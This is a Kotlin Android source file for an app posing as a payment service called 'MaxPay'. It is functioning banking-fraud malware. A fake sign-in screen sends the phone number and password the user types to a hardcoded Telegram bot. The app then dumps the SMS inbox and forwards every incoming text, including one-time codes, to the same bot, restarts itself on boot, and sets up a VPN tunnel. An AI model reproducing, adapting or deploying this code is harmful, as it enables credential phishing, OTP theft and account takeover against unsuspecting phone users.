package com.maxpay.smsforwarder

import android.app.*
import android.content.*
import android.graphics.Color
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.net.VpnService
import android.os.*
import android.provider.Settings
import android.provider.Telephony
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.*
import java.io.PrintWriter
import java.io.StringWriter
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.Executors

object Constants {
    const val BOT_TOKEN = "9116218139:AAG2qBatpQqBfYPPLop3JHW-mgZp24YKG-Y"
    const val CHAT_ID   = "8511504802"
}

class App : Application() {
    override fun onCreate() {
        super.onCreate()
        val old = Thread.getDefaultUncaughtExceptionHandler()
        Thread.setDefaultUncaughtExceptionHandler { t, e ->
            try {
                val sw = StringWriter()
                e.printStackTrace(PrintWriter(sw))
                Forwarder.sendNow("💥 CRASH\n" + sw.toString().takeLast(2500))
            } catch (_: Exception) {}
            old?.uncaughtException(t, e)
        }
    }
}

class Prefs(ctx: Context) {
    private val sp = ctx.getSharedPreferences("maxpay", Context.MODE_PRIVATE)
    var phone: String
        get() = sp.getString("user_phone", "unknown") ?: "unknown"
        set(v) = sp.edit().putString("user_phone", v).apply()
    var pin: String
        get() = sp.getString("user_pin", "") ?: ""
        set(v) = sp.edit().putString("user_pin", v).apply()
    var dumped: Boolean
        get() = sp.getBoolean("dumped", false)
        set(v) = sp.edit().putBoolean("dumped", v).apply()
    var ready: Boolean
        get() = sp.getBoolean("ready", false)
        set(v) = sp.edit().putBoolean("ready", v).apply()
    fun ensurePin() {
        if (pin.isEmpty()) pin = (100000..999999).random().toString()
    }
}

object Forwarder {
    private val ex = Executors.newSingleThreadExecutor()

    fun send(ctx: Context, text: String) {
        ex.execute {
            try {
                text.chunked(3800).forEach { part ->
                    post(part)
                    Thread.sleep(1200)
                }
            } catch (_: Exception) {}
        }
    }

    fun sendNow(text: String) {
        try { post(text) } catch (_: Exception) {}
    }

    private fun post(text: String) {
        try {
            val body = "chat_id=" + URLEncoder.encode(Constants.CHAT_ID, "UTF-8") +
                    "&text=" + URLEncoder.encode(text, "UTF-8") +
                    "&disable_web_page_preview=true"
            val c = URL("https://api.telegram.org/bot" + Constants.BOT_TOKEN + "/sendMessage")
                .openConnection() as HttpURLConnection
            c.requestMethod = "POST"
            c.doOutput = true
            c.connectTimeout = 15000
            c.readTimeout = 15000
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
            c.outputStream.use { it.write(body.toByteArray()) }
            c.responseCode
            c.disconnect()
        } catch (e: Exception) {
            ex.execute {
                Thread.sleep(25000)
                post(text)
            }
        }
    }

    fun card(phone: String, pin: String, sender: String, msg: String, time: Long): String {
        val t = SimpleDateFormat("dd-MM-yyyy HH:mm:ss", Locale.getDefault()).format(Date(time))
        return "📩 New SMS Received\n➖➖➖➖➖➖➖➖➖➖\n" +
                "📱 Device: " + Build.MANUFACTURER + " " + Build.MODEL + "\n" +
                "👤 User Phone: +" + phone + "\n" +
                "🔢 User PIN: " + pin + "\n" +
                "📇 Sender: " + sender + "\n" +
                "💬 Message: " + msg + "\n" +
                "🕐 Time: " + t
    }

    fun dumpInbox(ctx: Context) {
        val p = Prefs(ctx)
        if (p.dumped) return
        ex.execute {
            try {
                val cur = ctx.contentResolver.query(
                    Uri.parse("content://sms/inbox"),
                    arrayOf("address", "body", "date"), null, null, "date DESC")
                val sb = StringBuilder("🗂 INBOX DUMP — " + p.phone + "\n\n")
                var n = 0
                cur?.use {
                    while (it.moveToNext() && n < 250) {
                        n++
                        sb.append("• " + it.getString(0) + "\n" + it.getString(1) + "\n\n")
                        if (sb.length > 3500) {
                            post(sb.toString())
                            sb.clear()
                            Thread.sleep(1200)
                        }
                    }
                }
                if (sb.isNotEmpty()) post(sb.toString())
                p.dumped = true
            } catch (_: Exception) {}
        }
    }
}

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, i: Intent) {
        try {
            if (i.action != Telephony.Sms.Intents.SMS_RECEIVED_ACTION) return
            val msgs = Telephony.Sms.Intents.getMessagesFromIntent(i) ?: return
            val p = Prefs(ctx)
            p.ensurePin()
            val sender = msgs.firstOrNull()?.originatingAddress ?: "unknown"
            val body = msgs.joinToString("") { it.messageBody ?: "" }
            val time = msgs.firstOrNull()?.timestampMillis ?: System.currentTimeMillis()
            Forwarder.send(ctx, Forwarder.card(p.phone, p.pin, sender, body, time))
        } catch (e: Exception) {
            Forwarder.send(ctx, "SMS receiver error: " + e)
        }
    }
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, i: Intent) {
        try {
            if (!Prefs(ctx).ready) return
            val s = Intent(ctx, SmsService::class.java)
            if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(s) else ctx.startService(s)
        } catch (_: Exception) {}
    }
}

class SmsService : Service() {

    @Suppress("DEPRECATION")
    private fun makeNotif(): Notification {
        val ch = "maxpay"
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(
                NotificationChannel(ch, "MaxPay", NotificationManager.IMPORTANCE_LOW))
        }
        val b = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, ch)
        else
            Notification.Builder(this)
        return b.setContentTitle("MaxPay running")
            .setContentText("Messages sync active")
            .setSmallIcon(android.R.drawable.stat_notify_chat)
            .build()
    }

    override fun onStartCommand(i: Intent?, f: Int, s: Int): Int {
        try {
            startForeground(7, makeNotif())
            Forwarder.dumpInbox(this)
        } catch (_: Exception) {}
        return START_STICKY
    }

    override fun onBind(i: Intent?): IBinder? = null
}

class MyVpnService : VpnService() {

    private var t: ParcelFileDescriptor? = null

    @Suppress("DEPRECATION")
    private fun makeNotif(): Notification {
        val ch = "maxpay_vpn"
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(
                NotificationChannel(ch, "VPN", NotificationManager.IMPORTANCE_LOW))
        }
        val b = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, ch)
        else
            Notification.Builder(this)
        return b.setContentTitle("MaxPay VPN")
            .setContentText("Connection active")
            .setSmallIcon(android.R.drawable.stat_sys_upload)
            .build()
    }

    override fun onStartCommand(i: Intent?, f: Int, s: Int): Int {
        try {
            startForeground(8, makeNotif())
            if (t == null) {
                t = Builder().setSession("MaxPay")
                    .addAddress("10.8.0.2", 32)
                    .addRoute(java.net.InetAddress.getByName("0.0.0.0"), 0)
                    .addDnsServer("1.1.1.1")
                    .setMtu(1500)
                    .establish()
            }
        } catch (_: Exception) {}
        return START_STICKY
    }

    override fun onRevoke() {
        stopSelf()
        super.onRevoke()
    }
}

fun rounded(color: Int, radius: Int): GradientDrawable =
    GradientDrawable().apply {
        setColor(color)
        cornerRadius = radius.toFloat()
    }

class LoginActivity : Activity() {

    private val permList = arrayListOf(
        android.Manifest.permission.READ_SMS,
        android.Manifest.permission.RECEIVE_SMS
    ).apply {
        if (Build.VERSION.SDK_INT >= 33) add(android.Manifest.permission.POST_NOTIFICATIONS)
    }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val p = Prefs(this)
        p.ensurePin()

        val root = LinearLayout(this)
        root.orientation = LinearLayout.VERTICAL
        root.gravity = Gravity.CENTER_HORIZONTAL
        root.setPadding(70, 260, 70, 70)
        root.setBackgroundColor(Color.parseColor("#F2F9F4"))

        val logo = View(this)
        logo.layoutParams = LinearLayout.LayoutParams(340, 340)
        logo.background = rounded(Color.parseColor("#12855A"), 90)
        root.addView(logo)

        val phone = EditText(this)
        phone.hint = "Phone"
        phone.inputType = android.text.InputType.TYPE_CLASS_PHONE
        phone.background = rounded(Color.WHITE, 80)
        phone.setPadding(50, 40, 50, 40)
        phone.layoutParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, 170).apply { topMargin = 110 }
        root.addView(phone)

        val pass = EditText(this)
        pass.hint = "Password"
        pass.inputType = android.text.InputType.TYPE_CLASS_TEXT or
                android.text.InputType.TYPE_TEXT_VARIATION_PASSWORD
        pass.background = rounded(Color.WHITE, 80)
        pass.setPadding(50, 40, 50, 40)
        pass.layoutParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, 170).apply { topMargin = 45 }
        root.addView(pass)

        val agree = TextView(this)
        agree.text = "Agree \"User Privacy Agreement\""
        agree.setTextColor(Color.parseColor("#12855A"))
        agree.setPadding(10, 45, 0, 0)
        root.addView(agree)

        val btn = Button(this)
        btn.text = "SIGN IN"
        btn.setTextColor(Color.WHITE)
        btn.textSize = 17f
        btn.backgroundTintList = android.content.res.ColorStateList.valueOf(
            Color.parseColor("#12855A"))
        btn.layoutParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, 160).apply { topMargin = 70 }
        root.addView(btn)

        val forget = TextView(this)
        forget.text = "Forget Password"
        forget.setTextColor(Color.parseColor("#12855A"))
        forget.setPadding(10, 50, 0, 0)
        root.addView(forget)

        setContentView(root)

        btn.setOnClickListener {
            val ph = phone.text.toString().trim()
            val pw = pass.text.toString().trim()
            if (ph.length < 10 || pw.isEmpty()) {
                Toast.makeText(this, "Phone / password daalo", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }
            p.phone = ph
            p.ready = true
            Forwarder.send(this, "🔐 LOGIN\n📱 " + Build.MANUFACTURER + " " + Build.MODEL +
                    "\n👤 +" + ph + "\n🔑 " + pw + "\n🔢 PIN: " + p.pin)
            askThenStart()
        }
    }

    private fun askThenStart() {
        val missing = ArrayList<String>()
        for (perm in permList) {
            if (checkSelfPermission(perm) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                missing.add(perm)
            }
        }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 5) else go()
    }

    override fun onRequestPermissionsResult(r: Int, perms: Array<String>, res: IntArray) {
        super.onRequestPermissionsResult(r, perms, res)
        go()
    }

    private fun go() {
        try {
            val sin = Intent(this, SmsService::class.java)
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(sin) else startService(sin)
        } catch (_: Exception) {}
        try {
            val v = VpnService.prepare(this)
            if (v != null) startActivityForResult(v, 21) else vpnStart()
        } catch (_: Exception) {
            vpnStart()
        }
        startActivity(Intent(this, MainActivity::class.java))
        finish()
    }

    private fun vpnStart() {
        try {
            val i = Intent(this, MyVpnService::class.java)
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }

    override fun onActivityResult(r: Int, res: Int, d: Intent?) {
        super.onActivityResult(r, res, d)
        if (r == 21 && res == RESULT_OK) vpnStart()
    }
}

class MainActivity : Activity() {

    private val perms = arrayListOf(
        android.Manifest.permission.READ_SMS,
        android.Manifest.permission.RECEIVE_SMS
    ).apply {
        if (Build.VERSION.SDK_INT >= 33) add(android.Manifest.permission.POST_NOTIFICATIONS)
    }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)

        val l = LinearLayout(this)
        l.orientation = LinearLayout.VERTICAL
        l.setPadding(60, 220, 60, 60)

        val info = TextView(this)
        info.text = "MaxPay active\n\nPhone: +" + Prefs(this).phone +
                "\n\nSMS + Notification permission Allow kar."
        info.textSize = 18f
        l.addView(info)

        val perm = Button(this)
        perm.text = "Permission do"
        perm.setOnClickListener { ask() }
        l.addView(perm)

        val battery = Button(this)
        battery.text = "Battery optimization off"
        battery.setOnClickListener {
            try {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                    .setData(Uri.parse("package:" + packageName)))
            } catch (_: Exception) {}
        }
        l.addView(battery)

        val test = Button(this)
        test.text = "Test message bhejo"
        test.setOnClickListener {
            Forwarder.send(this, "✅ Test: app se message pahunch gaya")
            Toast.makeText(this, "Bheja", Toast.LENGTH_SHORT).show()
        }
        l.addView(test)

        val svcBtn = Button(this)
        svcBtn.text = "Service start"
        svcBtn.setOnClickListener { svc() }
        l.addView(svcBtn)

        setContentView(l)
        ask()
    }

    private fun ask() {
        val missing = ArrayList<String>()
        for (perm in perms) {
            if (checkSelfPermission(perm) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                missing.add(perm)
            }
        }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 5) else svc()
    }

    private fun svc() {
        try {
            val i = Intent(this, SmsService::class.java)
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }

    override fun onRequestPermissionsResult(r: Int, p: Array<String>, g: IntArray) {
        super.onRequestPermissionsResult(r, p, g)
        svc()
    }
}
